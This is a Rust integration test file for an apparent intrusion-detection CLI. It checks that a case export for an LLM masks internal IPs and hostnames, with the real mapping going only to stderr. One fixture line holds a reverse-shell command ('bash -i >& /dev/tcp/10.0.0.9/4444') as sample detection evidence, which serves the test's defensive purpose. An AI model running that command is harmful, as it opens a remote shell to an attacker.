// SPDX-License-Identifier: Apache-2.0
//! `vigil case <id> --export llm` against a fake core socket.
use serde_json::json;
use std::io::BufReader;
use std::os::unix::net::UnixListener;
use std::path::{Path, PathBuf};
use std::process::Command;
use vigil_proto::ipc::*;

fn sock(name: &str) -> PathBuf {
    let d = std::env::temp_dir().join(format!("vigil-export-{name}-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&d);
    std::fs::create_dir_all(&d).unwrap();
    d.join("view.sock")
}

/// A fake core that answers the export's three read-only requests.
fn fake_core(path: &Path) -> std::thread::JoinHandle<Vec<ToCore>> {
    let l = UnixListener::bind(path).unwrap();
    std::thread::spawn(move || {
        let mut seen = Vec::new();
        for c in l.incoming().take(3) {
            let mut c = c.unwrap();
            let mut r = BufReader::new(c.try_clone().unwrap());
            let req = read_msg::<_, ToCore>(&mut r).unwrap().unwrap();
            let replies = match req {
                ToCore::Case { id: 7 } => vec![FromCore::Case {
                    case: json!({
                        "id": 7, "severity": "high", "updated": "2026-12-09T10:00:00.000Z",
                        "findings": [{"rule_id": "reverse_shell_args", "severity": "high",
                                      "subject": {"pid": 300, "start_time_ns": 3000},
                                      "evidence": {"argv": "bash -i >& /dev/tcp/10.0.0.9/4444"}}],
                        "processes": [{"pid": 300, "start_time_ns": 3000}], "files": [], "ports": [], "actions": []
                    }),
                }],
                ToCore::Decisions { .. } => vec![FromCore::Decision {
                    record: json!({"seq": 1, "time": "t", "kind": "decision", "host": "box-under-test", "case_id": 7,
                                   "summary": {"en": "A shell on box-under-test connected out.", "tr": "box-under-test üzerinde bir kabuk dışarı bağlandı."}}),
                }],
                ToCore::Events { .. } => vec![],
                _ => vec![FromCore::Error { message: "unexpected".into() }],
            };
            for m in &replies {
                write_msg(&mut c, m).unwrap();
            }
            seen.push(req);
        }
        seen
    })
}

fn vigil(args: &[&str], socket: &Path) -> std::process::Output {
    Command::new(env!("CARGO_BIN_EXE_vigil")).arg("--socket").arg(socket).args(args).output().unwrap()
}

#[test]
fn export_prints_a_masked_package_on_stdout_only() {
    let p = sock("plain");
    let core = fake_core(&p);
    let out = vigil(&["case", "7", "--export", "llm"], &p);
    let stdout = String::from_utf8(out.stdout).unwrap();
    let stderr = String::from_utf8(out.stderr).unwrap();
    assert!(out.status.success(), "{stderr}");
    assert!(stdout.starts_with("# Vigil case 7"), "{stdout}");
    assert!(stdout.contains("IP_INT_1") && stdout.contains("HOST_1"), "{stdout}");
    assert!(!stdout.contains("10.0.0.9") && !stdout.contains("box-under-test"), "{stdout}");
    assert!(stderr.is_empty(), "{stderr}");
    let seen = core.join().unwrap();
    assert!(seen.contains(&ToCore::Case { id: 7 }), "{seen:?}");
    assert!(seen.iter().all(|r| matches!(r, ToCore::Case { .. } | ToCore::Decisions { follow: false, .. } | ToCore::Events { follow: false, .. })), "{seen:?}");
}

#[test]
fn show_mapping_goes_to_stderr() {
    let p = sock("mapping");
    let core = fake_core(&p);
    let out = vigil(&["case", "7", "--export", "llm", "--show-mapping", "--tr"], &p);
    let stdout = String::from_utf8(out.stdout).unwrap();
    let stderr = String::from_utf8(out.stderr).unwrap();
    assert!(out.status.success(), "{stderr}");
    assert!(stdout.contains("vakası 7") && stdout.contains("dışarı bağlandı"), "{stdout}");
    assert!(!stdout.contains("10.0.0.9"), "{stdout}");
    assert!(stderr.contains("IP_INT_1") && stderr.contains("10.0.0.9"), "{stderr}");
    assert!(stderr.contains("HOST_1") && stderr.contains("box-under-test"), "{stderr}");
    core.join().unwrap();
}

#[test]
fn show_mapping_needs_export() {
    let p = sock("needs");
    let out = vigil(&["case", "7", "--show-mapping"], &p);
    assert!(!out.status.success());
}
